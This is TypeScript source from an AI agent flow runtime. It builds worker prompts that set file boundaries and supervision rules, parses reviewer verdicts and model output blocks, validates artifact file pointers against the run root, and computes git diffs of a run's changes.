export function isEverydayWorkerRun(run: Pick<FlowRun, 'workerId' | 'sourceProjectPath'>): boolean {
  return !!run.workerId && !!run.sourceProjectPath && hasEverydayMarker(run.sourceProjectPath);
}

export function buildWorkerRunBoundary(
  run: Pick<FlowRun, 'workerId' | 'projectPath' | 'sourceProjectPath'>,
): string {
  if (!run.workerId || !run.sourceProjectPath) return '';
  return [
    'WORKER RUN FILE BOUNDARY — RUNTIME POLICY (higher priority than flow instructions)',
    `Disposable run root (your cwd): ${run.projectPath}`,
    `Persistent source project/workspace (READ-ONLY): ${run.sourceProjectPath}`,
    '',
    'You may read the persistent source, but you must not create, edit, overwrite, move, or',
    'delete anything there. Any absolute output destination under that source is stale and',
    'must be translated to a path inside the disposable run root. Put loose reports directly',
    'in the disposable run root using a relative filename; Overcli files completed worker',
    "deliverables into the worker's private cabinet. Never publish back to the persistent",
    'workspace from this run.',
    '',
    '---',
    '',
  ].join('\n');
}

/// Runtime-wide decision protocol for every worker-owned flow step. The
/// participant is free to decide and mutate the local run root; if it truly
/// lacks a decision, it asks the standing Worker in a machine-readable form
/// instead of turning a question into a failed step.
export function buildWorkerSupervisionBoundary(run: Pick<FlowRun, 'workerId'>): string {
  if (!run.workerId) return '';
  return [
    'WORKER SUPERVISION — RUNTIME POLICY',
    'This run is owned by a standing Worker. Make ordinary implementation and editorial',
    'decisions autonomously. You are already authorized to read, edit local files, change',
    'local code, and run tests/builds inside the run cwd; do not ask permission for those.',
    'The runtime separately pauses before any external action (push, deploy, publish, send,',
    'or service update), so do not manufacture an extra approval checkpoint yourself.',
    '',
    'If you cannot proceed because a real decision or missing fact is not available in the',
    'inputs or repository, emit exactly one question and no output block:',
    '<worker_question>your concise question, including the choice you need</worker_question>',
    'The owning Worker will answer in this conversation and you will continue automatically.',
    '',
    '---',
    '',
  ].join('\n');
}

export function buildWorkerAnswerBlock(question: string, answer: string): string {
  return [
    'YOUR WORKER ANSWERED THE FLOW',
    `<question>${question}</question>`,
    `<worker_answer>${answer}</worker_answer>`,
    'Treat this as the owning Worker\'s decision. Continue the same step now; do not ask the',
    'same question again. Produce the required output when the task is complete.',
    '',
    '---',
    '',
  ].join('\n');
}

/// Re-exported so the runtime's own callers and tests keep one import site.
/// The rule itself lives in shared/flows/workerQuestion.ts because the
/// renderer's timeline matcher has to agree with it exactly — when the two
/// had separate copies they drifted, and multi-paragraph questions stopped
/// matching their answers.
export { extractWorkerQuestion };

/// Decide whether a reviewer's produced artifact represents an APPROVAL.
/// The reviewer role prompts (see ../../shared/flows/roles.ts) instruct the
/// model to put "APPROVED" on its OWN line when the work is good, and to
/// list concrete problems otherwise. We mirror that contract:
///   - Approved IFF some line, after stripping leading markdown bullets /
///     emphasis / headings, BEGINS with the bare word "APPROVED" and is
///     not negated ("NOT APPROVED", "not approved").
///   - Anything else — explicit rejection markers (REJECTED, CHANGES
///     REQUESTED), or simply the absence of an approval line — counts as
///     NOT approved, so an ambiguous or rejecting review gates rather than
///     slipping through. This is deliberately conservative: the documented
///     contract is an explicit APPROVED line, so its absence means "stop
///     and let the human look."
export function isReviewApproved(reviewBody: string): boolean {
  const lines = reviewBody.split('\n');
  for (const raw of lines) {
    // Strip leading markdown noise: list bullets, blockquotes, heading
    // hashes, and bold/italic markers — so "**APPROVED**" or "- APPROVED"
    // still read as a bare verdict line.
    const line = raw
      .replace(/^[\s>#*_-]+/, '')
      .replace(/[*_`]+/g, '')
      // Drop a leading verdict label so "Verdict: APPROVED" /
      // "Decision: APPROVED" read as approvals — models routinely
      // prefix the word rather than putting it bare on its own line.
      // A negated verdict ("Verdict: NOT APPROVED") still fails the
      // test below because the remaining text starts with "NOT".
      .replace(/^(?:verdict|decision|result|status|outcome)\s*[:\-–]\s*/i, '')
      .trim();
    if (/^APPROVED\b/i.test(line)) return true;
  }
  return false;
}

/// What a `goto` retry needs to know about the failure that sent it back.
/// Built by `handleStepFailure` and consumed by the next `executeStep` of
/// the target step.
export interface FlowRetryFeedback {
  /// Step that failed (usually the reviewer that rejected the work).
  fromStepId: string;
  /// The failing step's output artifact name, when it produced one — e.g.
  /// `review.md`. Null when the step failed WITHOUT an artifact (missing
  /// <output> block, backend error).
  artifactName: string | null;
  /// The runtime's own one-line description of why the step failed.
  reason: string;
  /// 1-based retry number and the configured budget, so the target step
  /// knows how many shots it has left.
  attempt: number;
  maxRetries: number;
}

/// Render the "your owner corrected you mid-flight" preamble. Same shape as
/// `buildRetryFeedbackBlock`: a shouty header, a blank line, then substance.
/// Placed ahead of the step's inputs because those inputs were produced
/// BEFORE the correction and may contradict it.
export function buildSteerBlock(text: string, duringStepId?: string): string {
  const lines: string[] = [];
  lines.push('COURSE CORRECTION FROM YOUR OWNER — read this before your inputs.');
  lines.push('');
  lines.push(
    duringStepId
      ? `Received while step "${duringStepId}" was running. It supersedes anything in your inputs that conflicts with it.`
      : 'It supersedes anything in your inputs that conflicts with it.',
  );
  lines.push('');
  lines.push(`  ${text.trim()}`);
  lines.push('');
  lines.push(
    'Your inputs below were produced BEFORE this correction. Where they disagree with it, ' +
      'the correction wins — say so explicitly in your output rather than silently splitting the difference.',
  );
  return lines.join('\n');
}

/// Render the "you're being sent back, here's why" preamble prepended to a
/// `goto` target's prompt. Without this the retried step re-ran with only
/// its ORIGINAL inputs (e.g. `plan.md`) and no idea what the reviewer
/// objected to — so it would produce the same work and get rejected again
/// until the retry budget ran out. Kept pure so it can be unit-tested.
export function buildRetryFeedbackBlock(fb: FlowRetryFeedback): string {
  const lines: string[] = [];
  lines.push(
    `RETRY ${fb.attempt} of ${fb.maxRetries} — your previous attempt at this step was REJECTED.`,
  );
  lines.push('');
  lines.push(`Rejected by step "${fb.fromStepId}": ${fb.reason}`);
  if (fb.artifactName) {
    lines.push('');
    lines.push(
      `That step's full feedback is included below as input "${fb.artifactName}". ` +
        'Read it first — it is the authoritative list of what is wrong.',
    );
  }
  lines.push('');
  lines.push('How to handle this retry:');
  lines.push('  - Do NOT start over. The work already on disk is your starting point.');
  lines.push(
    "  - Repair the rejected attempt's own files in place. They are not protected prior deliverables; older successful files still are.",
  );
  lines.push(
    '  - Address EVERY concrete problem raised. If you disagree with one, fix the rest and say why in your output.',
  );
  lines.push(
    '  - Do not re-litigate or re-summarize the feedback; change the code, then emit your output block as usual.',
  );
  return lines.join('\n');
}

/// One-line gist of WHY a review rejected, for the failure message that
/// rides along with a `goto` retry (and shows in the step header). Prefers
/// an explicit verdict line ("Verdict: CHANGES REQUESTED"), falling back to
/// the first substantive line of the review. The full body is handed to the
/// retried step as an input regardless — this is just the headline.
export function summarizeReviewRejection(reviewBody: string): string | null {
  const lines = reviewBody.split('\n');
  const clean = (raw: string): string =>
    raw.replace(/^[\s>#*_-]+/, '').replace(/[*_`]+/g, '').trim();
  const cap = (line: string): string =>
    line.length > 200 ? `${line.slice(0, 200)}…` : line;
  for (const raw of lines) {
    const line = clean(raw);
    if (/^(?:verdict|decision|result|status|outcome)\s*[:\-–]/i.test(line)) return cap(line);
  }
  for (const raw of lines) {
    const line = clean(raw);
    if (line.length > 0) return cap(line);
  }
  return null;
}

/// Mark a one-line `displayText` as runtime-authored. Without it the turn
/// renders as a bubble on the user's side of the transcript, so housekeeping
/// the runtime did on its own reads as something the user typed — most
/// confusingly for the missing-output re-ask, which then looks like the user
/// interrupting their own flow to complain. Kept in sync with
/// FLOW_NOTE_MARKER in flowStepSections.ts.
export function flowNote(text: string): string {
  return `<!--flow-note-->${text}`;
}

/// The follow-up turn sent when a step's reply carried no `<output>` block
/// (see `reaskMissingOutput`). Deliberately short: it is read in a context
/// that already contains the full step contract, so restating the rules
/// competes with the deliverable for the model's attention. It names the two
/// recoverable cases explicitly — the artifact was written to a file, or it
/// was narrated in chat — because in both the model tends to answer "I
/// already did that" unless told the block itself is the missing part.
export function missingOutputReaskPrompt(
  outputName: string,
  allowFileRef = false,
  rejection?: { path: string; reason: PointerRejectionReason },
): string {
  // A refused pointer is a different conversation from a missing block: the
  // model already believes it complied, so repeating the generic instruction
  // gets the same pointer back. Name the file, name the reason, and take the
  // pointer form off the table for this turn.
  if (rejection) {
    return [
      `Your last reply pointed at "${rejection.path}" for <output name="${outputName}">, but the runtime could not accept that file: ${pointerRejectionExplanation(rejection.reason)}`,
      '',
      'Do not redo the work, and do not point at a file again this turn.',
      'Read the deliverable back and paste its full contents inline.',
      '',
      `Reply with ONLY this, and nothing else — no preamble, no commentary:`,
      `<output name="${outputName}">`,
      '... the complete deliverable ...',
      '</output>',
    ].join('\n');
  }
  const fileLines = [
    `  - If you wrote it to a file, read that file back and paste its full contents inside the block.`,
    ...(allowFileRef
      ? [
          `  - Or, if that file still holds the complete deliverable, point at it instead of retyping it:`,
          `    <output name="${outputName}" file="relative/path/to/the/file" />`,
        ]
      : []),
  ];
  return [
    `Your last reply did not contain an <output name="${outputName}"> block, so this step has nothing to hand to the next one.`,
    '',
    'Do not redo the work. Emit the deliverable you already produced:',
    ...fileLines,
    '  - If you described it in your reply, restate it in full inside the block.',
    '',
    `Reply with ONLY this, and nothing else — no preamble, no commentary:`,
    `<output name="${outputName}">`,
    '... the complete deliverable ...',
    '</output>',
  ].join('\n');
}

/// Plain-language version of a `PointerRejectionReason`, written for the
/// model that drew the pointer rather than for a log reader.
function pointerRejectionExplanation(reason: PointerRejectionReason): string {
  switch (reason) {
    case 'missing':
      return 'no readable file exists at that path inside this run\'s working directory';
    case 'stale':
      return 'nothing in this run wrote or changed that file, so it cannot be this step\'s deliverable';
    case 'oversized':
      return 'the file is too large to hand to the next step';
    case 'binary':
      return 'the file is not readable as UTF-8 text';
    case 'empty':
      return 'the file is empty';
  }
}

/// Pull the artifact body out of an assistant turn. Robust against the
/// failure modes smaller models routinely produce around the
/// `<output name="…">…</output>` contract:
///   - The model emits SEVERAL sibling blocks with the same name
///     (one per file it touched, or one per "round" of its own
///     reasoning). We concatenate all of them in document order.
///   - The model emits ONE outer block but with nested `<output …>`
///     and `</output>` tags inside the body (it interpreted the marker
///     as a section heading). We strip those leftover tags from the
///     body before returning it.
///   - The model uses unquoted or single-quoted name attributes.
///
/// Returns the cleaned body trimmed of surrounding whitespace, or
/// `null` when no matching block was found at all.
export function extractOutput(text: string, outputName: string): string | null {
  const escaped = outputName.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  // Scan greedily for every block whose name matches. Greedy `[\s\S]*?`
  // per match (non-greedy WITHIN a single match), but we iterate to
  // find ALL non-overlapping matches.
  const blockRe = new RegExp(
    `<output\\s+name=(?:"${escaped}"|'${escaped}'|${escaped})\\s*>([\\s\\S]*?)</output>`,
    'gi',
  );
  const bodies: string[] = [];
  let m: RegExpExecArray | null;
  while ((m = blockRe.exec(text)) !== null) {
    bodies.push(m[1]);
  }
  if (bodies.length === 0) return null;
  // Strip any spurious nested tags from each body — these come from
  // the model fragmenting its output across pseudo-rounds. Match BOTH
  // the same name AND any other name (the model sometimes invents
  // adjacent names).
  const noiseRe = /<\/?output(?:\s+name=(?:"[^"]*"|'[^']*'|[^\s>]+))?\s*>/gi;
  const cleaned = bodies.map((b) => b.replace(noiseRe, '').trim()).filter(Boolean);
  if (cleaned.length === 0) return null;
  return cleaned.join('\n').trim();
}

/// How many runs the unreviewed-run scan probes at once. Each run costs one
/// `git status` PER WORKTREE it forked, and a workspace run forks one per
/// member, so the unit of work behind a single slot is already several
/// subprocesses. Eight keeps the machine busy without turning a scan into a
/// process storm that starves the rest of the main process.
const UNREVIEWED_SCAN_CONCURRENCY = 8;

/// `Promise.all(xs.map(fn))` with a ceiling on how many are in flight, and
/// results in input order. Workers pull from a shared cursor rather than
/// being handed fixed slices, so one slow item can't leave the others idle.
async function mapWithConcurrency<T, R>(
  items: readonly T[],
  limit: number,
  fn: (item: T) => Promise<R>,
): Promise<R[]> {
  const out = new Array<R>(items.length);
  let next = 0;
  const worker = async (): Promise<void> => {
    for (;;) {
      const i = next++;
      if (i >= items.length) return;
      out[i] = await fn(items[i]);
    }
  };
  await Promise.all(Array.from({ length: Math.min(limit, items.length) }, worker));
  return out;
}

/// Hard cap on a filesystem-sourced artifact. Larger than the 256 KB
/// persistence cap in runsStore, so nothing realistic is refused; a file
/// past it falls back to the normal missing-output path rather than
/// pulling an unbounded blob into memory and into downstream prompts.
const MAX_OUTPUT_FILE_BYTES = 1024 * 1024;

/// Slack allowed between a step's start and its pointer file's mtime, to
/// absorb filesystem timestamp granularity. See `readArtifactFileBody`.
const MTIME_GRACE_MS = 1_000;

/// Pointer form of the output contract: `<output name="x" file="path" />`.
/// The model has already written the deliverable with its Write tool, so
/// re-typing it into the reply costs a full second decode of the artifact.
///
/// Returns the `file` attribute of the LAST matching tag, or null. Last, not
/// first, because the shape this has to survive is a model correcting itself
/// mid-reply ("…file=\"draft.md\" — sorry, I meant file=\"plan.md\""), and
/// taking the first match hands the run the stale draft. `extractOutput`
/// answers that same self-correction by concatenating every block it finds;
/// there is nothing to concatenate here, so the last claim wins instead.
export function extractOutputFileRef(text: string, outputName: string): string | null {
  const tagRe = /<output\s+([^>]*?)\/?>/gi;
  let m: RegExpExecArray | null;
  let last: string | null = null;
  while ((m = tagRe.exec(text)) !== null) {
    const attrs = m[1];
    const name = attrs.match(/\bname\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s"'>]+))/i);
    const file = attrs.match(/\bfile\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s"'>]+))/i);
    if (!name || !file) continue;
    const nameVal = (name[1] ?? name[2] ?? name[3] ?? '').trim();
    const fileVal = (file[1] ?? file[2] ?? file[3] ?? '').trim();
    if (nameVal.toLowerCase() !== outputName.toLowerCase()) continue;
    if (fileVal) last = fileVal;
  }
  return last;
}

/// Last-resort body extraction: an `<output>` block whose opening tag carries
/// EXTRA attributes (typically a `file=` pointer) around a real, typed body.
/// `extractOutput`'s regex requires the name attribute to be followed
/// immediately by `>`, so it cannot see these — which means a model that
/// emitted BOTH a broken pointer and the full deliverable would otherwise
/// have its deliverable thrown away. Only consulted after the pointer path
/// has failed; the strict form always wins when it matches.
export function extractOutputLooseBody(text: string, outputName: string): string | null {
  const escaped = outputName.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  const blockRe = new RegExp(
    `<output\\s+[^>]*\\bname\\s*=\\s*(?:"${escaped}"|'${escaped}'|${escaped})[^>]*>([\\s\\S]*?)</output\\s*>`,
    'gi',
  );
  const bodies: string[] = [];
  let m: RegExpExecArray | null;
  while ((m = blockRe.exec(text)) !== null) bodies.push(m[1]);
  const noiseRe = /<\/?output(?:\s+[^>]*)?>/gi;
  const cleaned = bodies.map((b) => b.replace(noiseRe, '').trim()).filter(Boolean);
  if (cleaned.length === 0) return null;
  return cleaned.join('\n').trim();
}

/// Resolve a pointer path against the run root, refusing anything that
/// escapes it. Mirrors the boundary rule behind
/// `workerPromptWritesToPersistentRoot`: a run may only source artifacts
/// from its own disposable working directory. Absolute paths are allowed
/// only when they land inside that root.
export function resolveArtifactFilePath(rawPath: string, runRoot: string): string | null {
  const cleaned = rawPath.trim().replace(/^["'<]+/, '').replace(/["'>]+$/, '').trim();
  if (!cleaned || cleaned.includes('\0')) return null;
  if (!runRoot) return null;
  const root = resolve(runRoot);
  const abs = isAbsolute(cleaned) ? resolve(cleaned) : resolve(root, cleaned);
  if (abs !== root && !abs.startsWith(root + sep)) return null;
  return abs;
}

/// Whether a body is an HTML document or fragment rather than prose about
/// one. Deliberately loose: any real element tag counts, so a fragment the
/// model typed inline is never second-guessed — only a body with no markup
/// at all (a markdown confirmation) is.
export function looksLikeHtml(body: string): boolean {
  return /<!doctype\s+html|<\/?(html|head|body|div|section|main|article|table|p|ul|ol|h[1-6]|span|style)\b[^>]*>/i.test(
    body,
  );
}

/// Read a pointer artifact's body. Returns null for anything that isn't a
/// readable, non-empty, in-budget, plausibly-textual regular file so the
/// caller can fall back to the inline contract.
///
/// `minMtimeMs` is the freshness floor — normally the start of the attempt
/// that emitted the pointer. It is what stops the pointer form from being a
/// way to pass off a file the step did NOT write: the inline contract could
/// only ever carry what the model actually produced, so without this check a
/// mistyped path (an input, a source file, a previous step's scratch) becomes
/// a plausible-looking artifact that nothing downstream can question. We only
/// accept a file the run itself created or updated — `resolveArtifactBody`
/// widens "the step" to "the run" for files git can show are the run's own
/// work, so a step that verified an already-correct file can still point at
/// it. Pass 0 to skip the check when no attempt timestamp is available.
export function readArtifactFileBody(absPath: string, minMtimeMs = 0): string | null {
  const read = readArtifactFile(absPath, minMtimeMs);
  return read.ok ? read.body : null;
}

/// Why a pointer file was refused. Carried into the reask prompt so the
/// follow-up turn can say what to do differently — a model told only "there
/// was no <output> block" re-sends the identical pointer and the step fails
/// on the same rejection twice.
export type PointerRejectionReason = 'missing' | 'stale' | 'oversized' | 'binary' | 'empty';

export type PointerRead =
  | { ok: true; body: string }
  | { ok: false; reason: PointerRejectionReason };

/// `readArtifactFileBody` with the refusal reason kept.
export function readArtifactFile(absPath: string, minMtimeMs = 0): PointerRead {
  let st: ReturnType<typeof statSync>;
  try {
    st = statSync(absPath);
  } catch {
    return { ok: false, reason: 'missing' };
  }
  try {
    if (!st.isFile()) return { ok: false, reason: 'missing' };
    if (st.size > MAX_OUTPUT_FILE_BYTES) return { ok: false, reason: 'oversized' };
    if (minMtimeMs > 0 && st.mtimeMs + MTIME_GRACE_MS < minMtimeMs) {
      return { ok: false, reason: 'stale' };
    }
    const raw = readFileSync(absPath, 'utf8');
    // Artifacts are text. A NUL byte means binary; U+FFFD means Node hit a
    // byte sequence that isn't valid UTF-8 and substituted the replacement
    // character. Either way the "artifact" would be mojibake, and every
    // downstream consumer (prompt injection, markdown render, diff parse)
    // treats it as prose. Refusing costs one reask; accepting corrupts the
    // rest of the run silently.
    if (raw.includes('\0') || raw.includes('�')) return { ok: false, reason: 'binary' };
    const body = raw.trim();
    return body.length > 0 ? { ok: true, body } : { ok: false, reason: 'empty' };
  } catch {
    return { ok: false, reason: 'missing' };
  }
}

/// Whether `abs` is part of what this run changed in `repoRoot` — uncommitted
/// (including untracked), or committed since `baselineCommit`.
///
/// This is the run-scoped version of the mtime floor. The property worth
/// defending is that a pointer can't hand the run a file the run did not
/// produce; the floor enforced the much stricter "written during THIS
/// attempt", which no re-run and no verify-only turn can satisfy — the file
/// is already correct, so nothing rewrites it and its mtime predates the
/// attempt forever. Git knows the difference between "the run wrote this"
/// and "this was already in the repo", which is the question actually being
/// asked.
export function pathChangedInRun(
  repoRoot: string,
  baselineCommit: string | undefined,
  abs: string,
  // Floor for the gitignored-file fallback below. `git status`/`git diff`
  // cannot see an ignored path at all, so unlike the tracked/untracked
  // branches above, there is no git signal that scopes an ignored file to
  // THIS run — every caller must pass the timestamp a file has to beat.
  // Required (not defaulted) so a new caller can't silently fall back to "any
  // ignored file that exists" the way the un-parameterized version did.
  runStartedAt: number,
): boolean {
  // `-uall` so an untracked file inside an untracked directory is listed by
  // name rather than collapsed into its parent.
  const status = runGit(['status', '--porcelain', '-uall', '--', abs], repoRoot);
  if (status.exitCode === 0 && status.stdout.trim() !== '') return true;
  // `git status` never lists an ignored file, so a run that legitimately wrote
  // to a gitignored path got a misleading "nothing wrote or changed that file".
  // `check-ignore` alone can't scope that to this run's own writes though —
  // it answers "is this path ignored", not "did this run produce it" — so a
  // pre-existing ignored file (`.env`, `node_modules/**`) would otherwise be
  // handed back as though the run had written it. Require its mtime to beat
  // the run's own floor, exactly like the tracked-file mtime check above it.
  const ignored = runGit(['check-ignore', '-q', '--', abs], repoRoot);
  if (ignored.exitCode === 0) {
    try {
      return statSync(abs).mtimeMs >= runStartedAt;
    } catch {
      return false;
    }
  }
  if (!baselineCommit) return false;
  const committed = runGit(['diff', '--name-only', baselineCommit, '--', abs], repoRoot);
  return committed.exitCode === 0 && committed.stdout.trim() !== '';
}

/// Which steps may be offered the pointer form: only ones that can write
/// files at all. Mirrors `resolvePermissionMode` — `step.tools` is an
/// authoritative allowlist for Ollama only; other backends' tool surface
/// is owned by their CLI.
export function stepCanWriteFiles(step: Pick<FlowStep, 'tools'>, backend: Backend): boolean {
  if (backend !== 'ollama') return true;
  const writeTools = new Set(['write_file', 'edit_file', 'bash']);
  return step.tools.some((t) => writeTools.has(t));
}

/// Whether this step's output contract should offer the pointer form at all.
/// Beyond "can it write files", `url` artifacts are excluded: a `pr_url` is
/// one line, so there is no duplicated decode to save, and sourcing it from a
/// file only adds a way for the run to record a URL nobody typed.
export function stepAllowsFileRef(
  step: Pick<FlowStep, 'tools' | 'output'>,
  backend: Backend,
): boolean {
  if (detectArtifactKind(step.output) === 'url') return false;
  return stepCanWriteFiles(step, backend);
}

/// Dispatch wrapper: single-repo runs get one `computeRunDiff`; workspace
/// runs walk each member's captured baseline and concatenate the diffs
/// with a `# <projectName>` header so the user can tell which repo each
/// chunk belongs to. Returns null when there's no baseline at all (e.g.
/// a non-git cwd) — callers should fall back to the model's `<output>`.
async function computeRunDiffForRun(run: FlowRun): Promise<string | null> {
  if (run.baselineCommitsByMember) {
    const measured = await Promise.all(Object.entries(run.baselineCommitsByMember).map(async ([name, info]) => {
      const d = await computeRunDiff(info.path, info.commit, run.baseBranch);
      return [name, d] as const;
    }));
    const blocks: string[] = [];
    let measuredMember = false;
    for (const [name, d] of measured) {
      if (d === null) continue;
      measuredMember = true;
      if (!d) continue;
      // Prefix each member's diff with a banner comment so a multi-repo
      // diff is readable when reviewed as one blob. `# ` keeps unified-
      // diff parsers happy — they treat unprefixed text as context.
      blocks.push(`# ${name}\n${d}`);
    }
    // An empty successful measurement is a real live value: hijack chat may
    // have reverted the final change, and a re-run must clear the old diff
    // rather than retain it. Null is reserved for "could not measure".
    if (blocks.length === 0) return measuredMember ? '' : null;
    return blocks.join('\n');
  }
  if (run.baselineCommit) {
    return computeRunDiff(run.projectPath, run.baselineCommit, run.baseBranch);
  }
  return null;
}

/// Files a run may leave without there being anything to check: what it
/// wrote down, not what it built.
const NOTE_FILE = /\.(?:md|markdown|txt)$/i;

/// `.txt` files that a build, installer, test or web server reads, so changing
/// one is a change to what the project does: dependency lists
/// (`requirements*.txt`, anything under a `requirements/` folder,
/// `constraints*.txt`), `CMakeLists.txt`, platform pins (`runtime.txt`,
/// `apt.txt`, `packages.txt`, `version.txt`), served files (`robots.txt`,
/// `ads.txt`, `app-ads.txt`, `security.txt`), and anything under a folder of
/// test data or resources (`testdata/`, `fixtures/`, `__snapshots__/`,
/// `resources/` and the like), where tests compare against it.
const NOT_NOTE_TXT =
  /(?:^|\/)(?:(?:requirements|test-?data|test_data|fixtures?|__snapshots__|snapshots|golden|resources)\/.*|[^/]*(?:requirements|constraints)[^/]*|cmakelists|runtime|apt|packages|version|robots|ads|app-ads|security)\.txt$/i;

/// Whether a changed path is only a note.
export function isNoteFile(path: string): boolean {
  return NOTE_FILE.test(path) && !NOT_NOTE_TXT.test(path);
}

/// Whether the run changed anything in its repo(s) since its baseline —
/// edits, commits, new files, deletions — beyond notes. True when it can't be
/// measured, so a step gated on it runs rather than being skipped on a guess.
/// Rename detection is off: a rename lists both its old and new path, so
/// `auth.ts` renamed to `auth.md` still counts as a code change.
export async function runChangedBeyondNotes(run: Pick<FlowRun, 'projectPath' | 'baselineCommit' | 'baselineCommitsByMember'>): Promise<boolean> {
  const repos = run.baselineCommitsByMember
    ? Object.values(run.baselineCommitsByMember).map((m) => ({ cwd: m.path, commit: m.commit }))
    : run.baselineCommit
      ? [{ cwd: run.projectPath, commit: run.baselineCommit }]
      : [];
  if (repos.length === 0) return true;
  for (const { cwd, commit } of repos) {
    const [tracked, untracked] = await Promise.all([
      runGitAsync(['diff', '--name-only', '--no-renames', commit], cwd),
      runGitAsync(['ls-files', '--others', '--exclude-standard'], cwd),
    ]);
    if (tracked.exitCode !== 0 || untracked.exitCode !== 0) return true;
    const paths = `${tracked.stdout}\n${untracked.stdout}`.split('\n').map((p) => p.trim()).filter(Boolean);
    if (paths.some((p) => !isNoteFile(p))) return true;
  }
  return false;
}

/// Snapshot the CURRENT working tree as a git tree object and return its
/// sha — tracked + untracked files, honoring .gitignore — WITHOUT touching
/// the repo's real index or working tree. We point git at a throwaway index
/// (GIT_INDEX_FILE), seed it from the real index so unchanged files keep
/// their stat cache (fast `add`), stage everything, then `write-tree`.
/// Returns null if any step fails so callers fall back to a baseline diff.
function snapshotWorktree(cwd: string): string | null {
  const tmpIndex = join(tmpdir(), `overcli-flow-index-${randomUUID()}`);
  try {
    // Seed the temp index from the real one so `git add -A` only re-hashes
    // files that actually changed. `--git-path index` resolves correctly
    // even for worktrees, where `.git` is a file, not a directory.
    const realIndex = runGit(['rev-parse', '--git-path', 'index'], cwd);
    if (realIndex.exitCode === 0) {
      const p = realIndex.stdout.trim();
      const abs = isAbsolute(p) ? p : join(cwd, p);
      try {
        copyFileSync(abs, tmpIndex);
      } catch {
        // No existing index (fresh repo) — git creates one in the temp path.
      }
    }
    const env: NodeJS.ProcessEnv = { GIT_INDEX_FILE: tmpIndex };
    const add = runGit(['add', '-A'], cwd, env);
    if (add.exitCode !== 0) return null;
    const tree = runGit(['write-tree'], cwd, env);
    if (tree.exitCode !== 0) return null;
    const sha = tree.stdout.trim();
    return sha || null;
  } finally {
    try {
      rmSync(tmpIndex, { force: true });
    } catch {
      // Best-effort cleanup of the throwaway index.
    }
  }
}

/// Diff a `from` tree-ish (a previous snapshot or the baseline commit)
/// against a fresh snapshot of the current worktree. Because both sides are
/// tree objects that already include untracked files, `git diff A B` reports
/// adds/edits/deletes with no untracked special-casing. Returns the filtered
/// diff plus the new snapshot sha (so the caller can advance its cursor), or
/// null on any git failure.
function computeIncrementalDiff(
  cwd: string,
  fromRef: string,
): { diff: string; snapshot: string } | null {
  const snapshot = snapshotWorktree(cwd);
  if (snapshot === null) return null;
  const r = runGit(['diff', '--no-color', '--no-ext-diff', fromRef, snapshot], cwd);
  if (r.exitCode !== 0) return null;
  return { diff: filterNoiseFromDiff(r.stdout).diff, snapshot };
}

/// Whether an Ollama participant's conversation must be replaced because it
/// belongs to a different step.
///
/// Cloud backends deliberately share ONE conversation per participant across a
/// run: the planner remembers its plan when it later reviews, and the
/// provider's prompt cache hits on the shared prefix. Locally neither applies,
/// and the sharing costs a great deal — the Ollama path replays the entire
/// prior transcript every round, so step N+1 opens with step N's instructions
/// still in context, including its `<output name="...">` contract. Observed
/// with gemma4:26b: a test step (output `test_report.md`) reading the build
/// step's prompt (output `diff`) reasoned itself to a standstill rather than
/// emit either. It was right — we had handed it two contradictory contracts.
/// Nothing is lost by starting clean: a step's inputs arrive as artifacts in
/// its own prompt.
///
/// Keys are `${participantId}:${stepId}`, so the same step retrying keeps its
/// conversation — a retry wants the failed attempt and the rejection feedback
/// in context, and its contract is unchanged.
export function ollamaConvNeedsReset(args: {
  backend: Backend;
  openedFor: string | undefined;
  wantedFor: string;
}): boolean {
  if (args.backend !== 'ollama') return false;
  if (args.openedFor === undefined) return false;
  return args.openedFor !== args.wantedFor;
}

/// Whether a step that produced no `<output>` block may still have its
/// artifact synthesized from the working tree.
///
/// An Ollama step that edits files with tools has already done the work by
/// the time it writes its closing message — the changes are on disk. Making
/// it ALSO hand-transcribe them inside `<output name="diff">` asks it to
/// restate in prose what the filesystem already records, and small local
/// models routinely finish their edits and simply stop. Failing there
/// discards minutes of correct work over a missing tag.
///
/// Restricted to Ollama on purpose. For the cloud backends a missing
/// `<output>` more often means the step derailed partway — leaving partial
/// edits behind — than that it forgot a tag, and promoting that to success
/// would bury a real failure. Local models have the opposite base rate, and
/// re-running one costs minutes rather than seconds.
///
/// Caller must still confirm the step actually changed something; see
/// `treeChanged`.
export function canSynthesizeDiffFromTree(args: {
  hasOutputBlock: boolean;
  kind: string;
  backend: Backend;
}): boolean {
  if (args.hasOutputBlock) return false;
  if (args.kind !== 'diff') return false;
  return args.backend === 'ollama';
}

/// True when a measured increment represents real work. A step that emitted
/// no `<output>` AND touched nothing has genuinely failed — there is no work
/// to rescue, and passing it on would hand the next step an empty diff.
export function treeChanged(incrementalDiff: string | null): boolean {
  return incrementalDiff !== null && incrementalDiff.trim().length > 0;
}

/// Where the run's diff should start. Normally the baseline commit, but when
/// the branch has since taken in the base branch (a merge or fast-forward
/// from main), diffing from the baseline sweeps in everyone else's merged
/// work: one run's diff reached 41 MB, nearly all of it a teammate's
/// committed data file. When the merge-base with the base branch has moved
/// past the baseline, start there instead, so only this branch's own
/// changes show. A base branch that can't be found keeps the baseline. A run
/// working on the base branch itself (`runIn: 'cwd'` on main) has HEAD as the
/// merge-base: moving there would drop the run's own commits, so the baseline
/// stays. (A feature branch fast-forwarded onto main has HEAD there too, but
/// nothing of its own before it: there the merge-base is right.)
export async function effectiveDiffBase(cwd: string, baselineCommit: string, baseBranch?: string): Promise<string> {
  const ref = await resolveBaseRef(cwd, baseBranch);
  if (!ref) return baselineCommit;
  // The answer depends only on HEAD, the base's tip and the branch name: one
  // call reads all three, and the answer is kept until one of them moves.
  const tip = await runGitAsync(['rev-parse', 'HEAD', ref, '--abbrev-ref', 'HEAD', '--'], cwd);
  const [headSha, refSha, abbrev] = tip.exitCode === 0 ? tip.stdout.split('\n').map((l) => l.trim()) : [];
  const key = headSha && refSha && abbrev ? [cwd, baselineCommit, ref, headSha, refSha, abbrev].join('\0') : null;
  const hit = key ? diffBaseCache.get(key) : undefined;
  if (hit) return hit;
  const from = await findDiffBase(cwd, baselineCommit, ref);
  if (key) remember(diffBaseCache, key, from, DIFF_CACHE_MAX);
  return from;
}

async function findDiffBase(cwd: string, baselineCommit: string, ref: string): Promise<string> {
  const current = await runGitAsync(['symbolic-ref', '--quiet', '--short', 'HEAD'], cwd);
  const branch = current.exitCode === 0 ? current.stdout.trim() : '';
